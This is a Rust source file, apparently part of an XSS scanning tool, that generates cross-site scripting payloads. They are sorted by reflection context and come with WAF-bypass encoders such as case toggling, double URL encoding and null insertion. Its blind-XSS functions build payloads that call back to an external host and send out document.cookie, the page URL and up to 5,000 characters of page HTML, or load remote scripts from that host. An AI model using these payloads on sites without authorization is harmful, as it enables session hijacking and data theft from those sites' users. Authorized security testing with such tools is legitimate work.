//! Payload generation, XSStrike/Dalfox style: context-aware first, generic second.

use crate::context::Context;

/// Unique marker used for reflection checks (kxss-style).
pub const MARKER: &str = "xsshunter7391";
/// Marker + special characters to see which chars survive unencoded.
pub fn probe() -> String {
    format!("{MARKER}<>\"'`")
}

/// Payloads tailored to the detected reflection context.
pub fn for_context(ctx: &Context) -> Vec<String> {
    let raw: &[&str] = match ctx {
        Context::Html => &[
            "<script>alert(1)</script>",
            "<svg onload=alert(1)>",
            "<img src=x onerror=alert(1)>",
            "<body onload=alert(1)>",
            "<iframe srcdoc=\"<script>alert(1)</script>\">",
            "<details open ontoggle=alert(1)>",
            "<math><mtext><script>alert(1)</script>",
        ],
        Context::AttributeDouble => &[
            "\"><script>alert(1)</script>",
            "\"><svg onload=alert(1)>",
            "\" onmouseover=\"alert(1)",
            "\" autofocus onfocus=\"alert(1)",
            "\"><img src=x onerror=alert(1)>",
        ],
        Context::AttributeSingle => &[
            "'><script>alert(1)</script>",
            "'><svg onload=alert(1)>",
            "' onmouseover='alert(1)",
            "' autofocus onfocus='alert(1)",
            "'><img src=x onerror=alert(1)>",
        ],
        Context::AttributeUnquoted => &[
            "x onmouseover=alert(1)",
            "x autofocus onfocus=alert(1)",
            "><svg onload=alert(1)>",
            "><script>alert(1)</script>",
        ],
        Context::Script => &[
            "\";alert(1);//",
            "';alert(1);//",
            "</script><svg onload=alert(1)>",
            "`-alert(1)-`",
            "${alert(1)}",
            "\\\";alert(1);//",
        ],
        Context::Comment => &[
            "--><script>alert(1)</script><!--",
            "--><svg onload=alert(1)><!--",
        ],
        Context::UrlAttribute => &[
            "javascript:alert(1)",
            "data:text/html,<script>alert(1)</script>",
            "\"><svg onload=alert(1)>",
        ],
        Context::Css => &["</style><script>alert(1)</script>", "expression(alert(1))"],
        Context::Unknown => &[],
    };
    let mut out: Vec<String> = raw.iter().map(|s| s.to_string()).collect();
    out.extend(generic());
    out.sort();
    out.dedup();
    out
}

/// Generic payloads tried regardless of context (WAF-bypass variants included).
pub fn generic() -> Vec<String> {
    [
        "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
        "<ScRiPt>alert(1)</ScRiPt>",
        "<svg/onload=alert(1)>",
        "<img src=x onerror=alert`1`>",
        "<a href=\"javas&#x09;cript:alert(1)\">click</a>",
        "<<script>alert(1);//<</script>",
        "<svg><script>alert&#40;1&#41;</script>",
        "\"'><svg onload=alert(1)>",
        "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
        "<details open ontoggle=alert(1)>",
        "<body onpointerover=alert(1)>",
        "<input autofocus onfocus=alert(1)>",
        "<video><source onerror=alert(1)>",
        "<math><mtext></mtext><script>alert(1)</script></math>",
        "{{constructor.constructor('alert(1)')()}}",
        "\"><svg/onload=alert(1)>/*'-alert(1)-'*/",
    ]
    .iter()
    .map(|s| s.to_string())
    .collect()
}

pub const PROBE_CHARS: &[char] = &['<','>','"', '\'', '`','(',')','{','}',';','/','='];
pub const ENCODER_ORDER: &[&str] = &["none","html_entity_numeric","url","case_toggle","unicode_js_escape","double_url","mixed_null"];
pub fn random_marker(n: usize) -> String {
    use std::time::{SystemTime, UNIX_EPOCH};
    let mut x = SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_nanos() as u64).unwrap_or(0x9e3779b97f4a7c15) ^ (std::process::id() as u64).wrapping_mul(0x2545F4914F6CDD1D);
    let chars=b"abcdefghijklmnopqrstuvwxyz0123456789";
    (0..n).map(|_| { x ^= x<<13; x ^= x>>7; x ^= x<<17; chars[(x%36) as usize] as char }).collect()
}
fn pct(s:&str)->String{ s.bytes().map(|b| format!("%{:02X}",b)).collect() }
pub fn encode(name:&str, s:&str)->String{ match name {
    "url"=>pct(s), "double_url"=>pct(&pct(s)),
    "case_toggle"=>s.chars().enumerate().map(|(i,c)| if i%2==0{c.to_ascii_uppercase()}else{c.to_ascii_lowercase()}).collect(),
    "html_entity_numeric"=>s.chars().map(|c| if "<>\"'".contains(c){format!("&#x{:x};",c as u32)}else{c.to_string()}).collect(),
    "unicode_js_escape"=>s.chars().map(|c| if "<>\"'();".contains(c){format!("\\u{:04x}",c as u32)}else{c.to_string()}).collect(),
    "mixed_null"=>s.replace('<',"<\u{0}").replace('>',"\u{0}>"),
    _=>s.to_string(),
}}
/// Advanced blind payloads: tokenised beacon, DOM-snapshot capture, polyglot.
pub fn blind_token(callback:&str, token:&str)->Vec<String>{
    let beacon=format!("{}/{}",callback.trim_end_matches('/'),token);
    vec![
        format!("<script src=\"{beacon}\"></script>"),
        format!("<img src=x onerror=\"fetch('{beacon}')\">"),
        format!("<svg onload=\"fetch('{beacon}')\">"),
        format!("\"><script src=\"{beacon}\"></script>"),
        format!("'><script src=\"{beacon}\"></script>"),
        format!("<script>fetch(\"{beacon}\",{{method:\"POST\",body:JSON.stringify({{html:document.documentElement.outerHTML.slice(0,5000),cookie:document.cookie,url:location.href}})}})</script>"),
        format!("\"></script></style></title></textarea>--><svg onload=\"fetch('{beacon}/polyglot')\">"),
    ]
}

/// Blind XSS payloads that call back to `callback` (e.g. your XSS Hunter / interactsh URL).
/// The callback host is embedded; no payload is sent unless --blind-inject is used.
pub fn blind(callback: &str) -> Vec<String> {
    let cb = callback.trim_end_matches('/');
    vec![
        format!("\"><script src={cb}></script>"),
        format!("<script src={cb}></script>"),
        format!("<img src=x onerror=\"fetch('{cb}?c='+document.cookie)\">"),
        format!("<svg onload=\"fetch('{cb}?u='+location.href)\">"),
        format!("'\"><svg onload=\"import('{cb}')\">"),
        format!("<iframe srcdoc=\"<script src={cb}></script>\">"),
        format!("javascript:fetch('{cb}')"),
    ]
}
